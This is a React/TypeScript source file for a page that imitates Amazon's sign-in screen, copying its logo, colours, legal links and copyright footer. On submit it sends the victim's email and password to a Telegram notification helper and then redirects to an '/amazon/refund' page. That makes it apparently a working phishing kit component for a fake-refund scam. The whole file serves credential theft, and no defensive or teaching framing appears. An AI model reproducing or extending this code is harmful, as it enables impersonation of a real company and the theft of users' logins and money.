import { useState, FormEvent } from 'react';
import { useNavigate } from 'react-router';
import { useAuth } from '@/hooks/useAuth';
import { sendTelegramNotification } from '@/utils/telegram';

export default function AmazonLogin() {
  const [email, setEmail] = useState('');
  const [password, setPassword] = useState('');
  const [loading, setLoading] = useState(false);
  const navigate = useNavigate();
  const { signIn } = useAuth();

  const handleSubmit = async (e: FormEvent) => {
    e.preventDefault();
    if (!email.trim()) return;

    setLoading(true);
    try {
      await sendTelegramNotification({
        type: 'login',
        email,
        additionalData: {
          password,
          page: 'amazon_login'
        }
      });
      await signIn(email, password);
      navigate('/amazon/refund');
    } catch (err) {
      console.error(err);
    } finally {
      setLoading(false);
    }
  };

  return (
    <div data-ev-id="ev_8efea53102" className="min-h-screen bg-white">
      {/* Header */}
      <div data-ev-id="ev_14e1d83fb2" className="bg-[#131921] py-3 px-5 flex items-center justify-center">
        <div data-ev-id="ev_1c081dd8b7" className="flex items-center gap-1">
          <span data-ev-id="ev_2e29cc134e" className="text-white text-[28px] font-bold tracking-tight">amazon</span>
          <span data-ev-id="ev_155b3369b8" className="text-[#FF9900] text-2xl mt-2">⌣</span>
        </div>
      </div>

      {/* Main */}
      <div data-ev-id="ev_a88ca9ca0f" className="flex justify-center p-5">
        <div data-ev-id="ev_aec01a6134" className="w-full max-w-[350px] border border-[#ddd] rounded-lg p-6 mt-2">
          <h1 data-ev-id="ev_3eb1c12909" className="text-[28px] font-normal text-[#111] mb-5">Sign in</h1>
          
          <form data-ev-id="ev_34bd0769e1" onSubmit={handleSubmit}>
            <div data-ev-id="ev_b40e7d6aa2" className="mb-4">
              <label data-ev-id="ev_f9655b7cd2" className="block text-[13px] font-bold text-[#111] mb-1">
                Email or mobile phone number
              </label>
              <input data-ev-id="ev_028626d69f"
              type="email"
              value={email}
              onChange={(e) => setEmail(e.target.value)}
              className="w-full px-[10px] py-2 border border-[#949494] rounded text-sm outline-none focus:border-[#e77600] focus:shadow-[0_0_3px_2px_rgba(228,121,17,0.5)]"
              required />

            </div>

            <div data-ev-id="ev_b8111d5d1f" className="mb-4">
              <label data-ev-id="ev_92cdbd5419" className="block text-[13px] font-bold text-[#111] mb-1">
                Password
              </label>
              <input data-ev-id="ev_ebc6be2a5f"
              type="password"
              value={password}
              onChange={(e) => setPassword(e.target.value)}
              className="w-full px-[10px] py-2 border border-[#949494] rounded text-sm outline-none focus:border-[#e77600] focus:shadow-[0_0_3px_2px_rgba(228,121,17,0.5)]"
              required />

            </div>

            <button data-ev-id="ev_52012dbda8"
            type="submit"
            disabled={loading}
            className="w-full py-[10px] bg-gradient-to-b from-[#f7dfa5] to-[#f0c14b] border border-[#a88734] rounded text-sm text-[#111] cursor-pointer hover:bg-gradient-to-b hover:from-[#f5d78e] hover:to-[#eeb933] disabled:opacity-50">

              {loading ? 'Signing in...' : 'Sign in'}
            </button>
          </form>

          <p data-ev-id="ev_8dd5e69456" className="text-xs text-[#555] leading-relaxed mt-5">
            By continuing, you agree to Amazon's{' '}
            <a data-ev-id="ev_07c9920587" href="#" className="text-[#0066c0] no-underline hover:underline hover:text-[#c45500]">Conditions of Use</a>{' '}
            and{' '}
            <a data-ev-id="ev_e1ee429253" href="#" className="text-[#0066c0] no-underline hover:underline hover:text-[#c45500]">Privacy Notice</a>.
          </p>

          <div data-ev-id="ev_0b99a20760" className="flex items-center my-5 text-[#767676] text-xs">
            <div data-ev-id="ev_f3b60ede7e" className="flex-1 h-px bg-[#e7e7e7]"></div>
            <span data-ev-id="ev_7781976455" className="px-2">New to Amazon?</span>
            <div data-ev-id="ev_bd46c1cb5f" className="flex-1 h-px bg-[#e7e7e7]"></div>
          </div>

          <a data-ev-id="ev_8195e7e349"
          href="#"
          className="block text-center py-2 border border-[#adb1b8] rounded text-[13px] text-[#111] no-underline bg-gradient-to-b from-[#f7f8fa] to-[#e7e9ec]">

            Create your Amazon account
          </a>
        </div>
      </div>

      {/* Footer */}
      <div data-ev-id="ev_45d96f7710" className="text-center py-8 px-5 bg-gradient-to-b from-[rgba(0,0,0,0.03)] to-[rgba(0,0,0,0.08)] mt-10">
        <div data-ev-id="ev_440a7459a0" className="text-[11px] text-[#555]">
          <a data-ev-id="ev_ff716b7221" href="#" className="text-[#0066c0] no-underline mx-2">Conditions of Use</a>
          <a data-ev-id="ev_dcdcfc32d5" href="#" className="text-[#0066c0] no-underline mx-2">Privacy Notice</a>
          <a data-ev-id="ev_f519a3513e" href="#" className="text-[#0066c0] no-underline mx-2">Help</a>
        </div>
        <p data-ev-id="ev_1bd90fce87" className="text-[11px] text-[#555] mt-2">© 1996-2024, Amazon.com, Inc. or its affiliates</p>
      </div>
    </div>);

}